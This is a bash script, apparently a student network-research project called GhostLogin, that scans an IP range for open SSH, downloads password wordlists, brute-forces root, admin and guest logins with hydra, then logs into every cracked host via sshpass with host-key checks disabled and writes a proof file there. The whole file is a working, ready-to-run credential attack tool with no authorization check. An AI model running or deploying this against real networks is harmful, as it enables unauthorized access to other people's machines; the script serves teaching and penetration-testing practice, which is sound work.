#!/bin/bash
# ============================================================
# GhostLogin — Network Research
# Description: GHOSTLOGIN finds the hosts that expose SSH, tests the credentials it was given, and runs one verification command on every machine it reaches, without a single interactive session.
# Student:   Agam Solomon (s17)
# Class:     TMagen7736001
# Program:   NX201 — Network Research
# Lecturer:  Michael Kliot
# Github: https://github.com/agamsol/GhostLogin-Project
# ============================================================


github_url='https://raw.githubusercontent.com/agamsol/GhostLogin-Project/refs/heads/main'
keyword_rockyou_url="${github_url}/rockyou.txt.gz"
ghostlogin_ascii_art='''
    ________               __     __                _
   / ____/ /_  ____  _____/ /_   / /   ____  ____ _(_)___
  / / __/ __ \/ __ \/ ___/ __/  / /   / __ \/ __ `/ / __ \
 / /_/ / / / / /_/ (__  ) /_   / /___/ /_/ / /_/ / / / / /
 \____/_/ /_/\____/____/\__/  /_____/\____/\__, /_/_/ /_/
                                         /____/
'''
# Future: keyword_lists_url='https://github.com/danielmiessler/SecLists/archive/master.zip'

# ---
# 01 User Input and Validation
# ✅ 1.1 Ask the user for an IP range or subnet to scan.
# ✅ 1.2 Check that the range is written correctly.
# --

function logger {
    # Log messages prefixed by date and print to stdout
    # Params:
    #   -d     - Do not print the log to stdout
    #   --init - Initiate the logger function resetting the filenames
    # Examples:
    #     logger [--init] [-d] <message>

    local parts=()
    local arg
    local no_stdout=false

    for arg in "$@"; do
        [[ "$arg" == "-d" ]] && { no_stdout=true; continue; }
        [[ "$arg" == "--init" ]] && continue
        parts+=("$arg")
    done

    message="${parts[*]}"

    if [[ "$1" == "--init" ]]; then

        # Future: Add an option to take old latest file and rename it to the date it was created in.

        message="Initiating logger function at ${BASH_SOURCE[0]}"
        > logs/latest.log

    fi

    mkdir -p logs

    printf '[%s] %b\n' "$(date '+%Y-%m-%d %H:%M:%S')" "$message" >> logs/latest.log

    if [[ "$no_stdout" == false ]]; then
        printf '%b\n' "$message"
    fi

}

function validate_ip_range {
    # Validate the given IP Address and CIDR
    # Params:
    #   $1 - IP Address + CIDR
    # Examples:
    #     0-255.0-255.0-255.0-255/0-32
    #     192.168.1.0/24
    # Returns:
    #     Status code of whether the regex was found or not
    #     0 - Valid Regex
    #     1 - Invalid Regex

    octet_regex='(25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])'
    cidr_regex='([0-9]|1[0-9]|2[0-9]|3[0-2])'

    valid_regex="^(${octet_regex}\.${octet_regex}\.${octet_regex}\.${octet_regex}/$cidr_regex)$"

    echo "$1" | grep -Eq "$valid_regex"

    return $? # Return the status code from grep
}

function decide_worker {
    # Decide what tool is better for the task based on CIDR
    # [Creativity] Adaptive scanner selection:
    # Large ranges (/0–/23, 512+ hosts) use masscan for raw speed;
    # smaller ranges use nmap for more reliable, detailed results.
    # The /23 cutoff is where sweep speed starts to outweigh nmap's detail.
    #
    # Decide what tool is better for the task based on CIDR
    # Params:
    #   $1 - IP Address + CIDR (matches the validate_ip_range)
    # Returns:
    #     Status code of whether to use masscan or nmap
    #     0 - Using nmap (default)
    #     1 - Using Masscan

    parsed_cidr_int=$(echo "$1" | cut -d '/' -f 2)

    if [[ $parsed_cidr_int -ge 0 && $parsed_cidr_int -le 23 ]]; then

        return 1

    fi

    return 0
}

# ---
# 02 Scanning for SSH Services
# ✅ 2.1 Scan the validated IP range for hosts that are running SSH.
# ✅ 2.2 Collect and list every IP address with an active SSH service
# --

function bulk_scan_services {

    scan_tool=$1
    hosts_recorded=()

    if [[ $scan_tool -eq 0 ]]; then

        logger "Launching Nmap Scan . . ."

        scan_results=$(sudo nmap -p 22 $ip_range -oG - | grep 'open' | awk '{print $2}')

    else

        logger "Launching Masscan Scan . . ."

        scan_results=$(sudo masscan -p 22 --range $ip_range --wait 0 | grep 'Discovered open' | awk '{print $6}')

    fi

    >hosts.txt

    if [[ -z "$scan_results" ]]; then
        logger "No hosts with SSH service were found in ${ip_range}."
        return 1
    fi

    while IFS= read -r entry; do

        [[ -z "$entry" ]] && continue   # skip any blank line defensively

        echo "Host $entry has SSH Service open."
        hosts_recorded+=("$entry")
        echo "$entry" >>hosts.txt


    done <<< "$scan_results"

    hosts_scan_completed=$(printf "%s, " "${hosts_recorded[@]}")
    hosts_scan_completed="${hosts_scan_completed%, }"

    logger "SSH is enabled and accessible on the following hosts: ${hosts_scan_completed}" -d

}

# ---
# 03 Credential Testing
# ✅ 3.1 Let the tool use a built-in list of SSH credentials, or a credentials file supplied by the user.
# ✅ 3.2 Try those credentials against the hosts you found.
# --

function get_file {
    # Download Files to current directory
    # Params:
    #   $1 - Download URL
    #   $2 - Name of output file
    # Examples:
    #     https://example.com/keywords.txt
    # Returns:
    #     Status code of whether the download completed
    #     0 - Download success
    #     1 - Download Failed

    download_url=$1
    output_file=$2

    logger "Downloading file from '${download_url}'.\n\t\tOutput file: '${output_file}'"

    sudo mkdir -p "$(dirname "${output_file}")"
    sudo wget -c "${download_url}" -O "${output_file}" -q --show-progress

    return $?
}

function select_wordlist {
    # Function that displays and allows to select a wordlist
    # Returns:
    #     Status code of whether the download completed
    #     0 - Wordlist has been selected
    #     1 - Wordlist selection canceled

    default_options=("Short wordlist (Default)" "RockYou" "Custom wordlist")

    while true; do

        counter=1
        selected_choice=

        echo 'Select a wordlist by its corresponding number: '

        for word_list in "${default_options[@]}"; do

            echo -e "\t[${counter}] ${word_list}"
            ((counter++))

        done

        read -rp "--> " selection

        if [[ "$selection" =~ ^[1-9][0-9]*$ ]] && [[ -v default_options[selection-1] ]]; then

            index=$((selection - 1))
            selected_choice="${default_options[index]}"

            echo "selected_choice: $selected_choice"

            case "$selected_choice" in
                "RockYou")

                    if [[ -e "/usr/share/wordlists/rockyou.txt.gz" && ! -e "/usr/share/wordlists/rockyou.txt" ]]; then

                        sudo gunzip "/usr/share/wordlists/rockyou.txt.gz"
                        wordlist_path='/usr/share/wordlists/rockyou.txt'

                    elif [[ -e "/usr/share/wordlists/rockyou.txt" ]]; then

                        wordlist_path='/usr/share/wordlists/rockyou.txt'

                    else

                        get_file "$keyword_rockyou_url" '/usr/share/wordlists/rockyou.txt.gz'
                        sudo gunzip "/usr/share/wordlists/rockyou.txt.gz"
                        wordlist_path='/usr/share/wordlists/rockyou.txt'

                    fi
                    logger "Wordlist selected: ${wordlist_path}"
                    return 0
                ;;
                "Custom wordlist")

                    while true; do

                        read -p "Enter the wordlist path (or 'back' to return) --> " wordlist_path


                        if [[ "${wordlist_path,,}" == "back" ]]; then

                            wordlist_path=
                            return 1

                        elif [[ ! -r "$wordlist_path" ]]; then
                            logger "File not found: '$wordlist_path'"
                            continue

                        else

                            logger "Wordlist selected: ${wordlist_path}"
                            return 0

                        fi

                    done
                ;;
                "Short wordlist (Default)" | "")
                    if [[ ! -e "/usr/share/wordlists/short-wordlist.txt" ]]; then

                        get_file "$github_url/short-wordlist.txt" '/usr/share/wordlists/short-wordlist.txt'

                    fi
                    wordlist_path='/usr/share/wordlists/short-wordlist.txt'

                    logger "Wordlist selected: ${wordlist_path}"
                    return 0
                ;;

            esac

        elif [[ "${selection,,}" == "" ]]; then

            wordlist_path='/usr/share/wordlists/short-wordlist.txt'
            return 0

        else

            echo "Error: Invalid Selection $selected_choice"
            sleep 2
            continue

        fi

    done

}

function start_attack {
    # Start the attack on the hosts that has the ssh service running
    # Params:
    #   $1 - Wordlist file path
    # Returns:
    #     File output 'creds.txt' including the ssh user & password

    wordlist_path=$1

    usernames=("root" "admin" "guest")
    userfile="$(mktemp)"

    printf '%s\n' "${usernames[@]}" > "$userfile"

    logger "Starting SSH credential attack with hydra — users: $(IFS=, ; echo "${usernames[*]}")"

    >ssh-hits.txt

    hydra \
        -L "$userfile" \
        -P "$wordlist_path" \
        -M 'hosts.txt' \
        -t 4 -I \
        -o ssh-hits.txt \
        ssh

    grep -F '[22][ssh]' "ssh-hits.txt" | awk '{print $3":"$5":"$7}' | sort -u > creds.txt

    rm -f "$userfile"
    rm -f ssh-hits.txt

    logger "Hydra attack has successfully finished." -d

    return
}

function execute_remote {
    # Connect and execute a command on the ssh-hits.txt hosts.
    # Params:
    #   $1 - SSH Hits file (format: host:user:pass)

    ssh_hits_file=$1

    # Iterate through the hosts and connect to them
    # Once connected - create a GhostLogin proof file that proves the connection
        while IFS=: read -r host user pass; do
        [[ -z "$host" || "$host" == \#* ]] && continue

            if proof=$(sshpass -p "$pass" ssh \
                -o StrictHostKeyChecking=no \
                -o UserKnownHostsFile=/dev/null \
                -o ConnectTimeout=5 \
                "$user@$host" \
                'echo "GhostLogin proof $(hostname) $(date -u +%FT%TZ)" > "$HOME/.ghostlogin_proof" && echo "GhostLogin: reached $(hostname) as $(id -un) — proof written to $HOME/.ghostlogin_proof at $(date -u +%FT%TZ)"' \
                2>/dev/null); then
            logger "$proof"
        else
            logger "GhostLogin: could NOT reach $user@$host"
        fi
    done < "$ssh_hits_file"


    most_repeated_username=$(cat "$ssh_hits_file" | awk -F ':' '{print $2}' | sort | uniq -c | sort -n | awk '{print $2}' | tail -n 1)
    most_repeated_password=$(cat "$ssh_hits_file" | awk -F ':' '{print $3}' | sort | uniq -c | sort -n | awk '{print $2}' | tail -n 1)

    echo -e """
-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-$ghostlogin_ascii_art
            Credential Pairs: $(cat "$ssh_hits_file" | wc -l)
            Most repeated username: $most_repeated_username
            Most repeated password: $most_repeated_password

            Processed hosts and credentials are at $ssh_hits_file
-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-

"""

    logger "Attack finished on $(cat "$ssh_hits_file" | wc -l) hosts.\n\t\tMost repeated username: $most_repeated_username\n\t\tMost repeated password: $most_repeated_password\n\n\t\tProcessed hosts and credentials are at $ssh_hits_file" -d

    echo "Press any key to continue..."
    read -s -n 1
    return
}

sudo -v
logger '--init'


while true; do
    # Ask for a valid IP and CIDR until it matches the pattern

    echo """${ghostlogin_ascii_art}
                Welcome to GhostLogin!

    Examples:
    - 192.168.1.50/32 - Scan a single device (192.168.1.50)
    - 192.168.1.0/24  - Scan a standard local network (192.168.1.0 - 192.168.1.255, 256 IPs)
    - 192.168.0.0/16  - Scan a large network (192.168.0.0 - 192.168.255.255, 65,536 IPs)
    - 10.0.0.0/8      - Scan an enterprise network (10.0.0.0 - 10.255.255.255, 16.7M IPs — slow)

    Type 'exit' to close GhostLogin . . .
    """
    read -p 'Enter an IP range --> ' ip_range
    # ip_range='192.168.1.1/24'

    if [[ "${ip_range,,}" == "exit" ]]; then

        echo "Goodbye!"
        exit

    fi

    validate_ip_range $ip_range

    if [ $? != 0 ]; then
        echo "The entry provided is invalid, Please look at the examples..."
        sleep 3
        clear
        continue
    fi

    decide_worker "$ip_range"; tool_chosen=$?

    # Only continue to credential testing if SSH hosts were actually found.
    if bulk_scan_services $tool_chosen; then
        select_wordlist
        start_attack "$wordlist_path"
        execute_remote "creds.txt"
    fi

done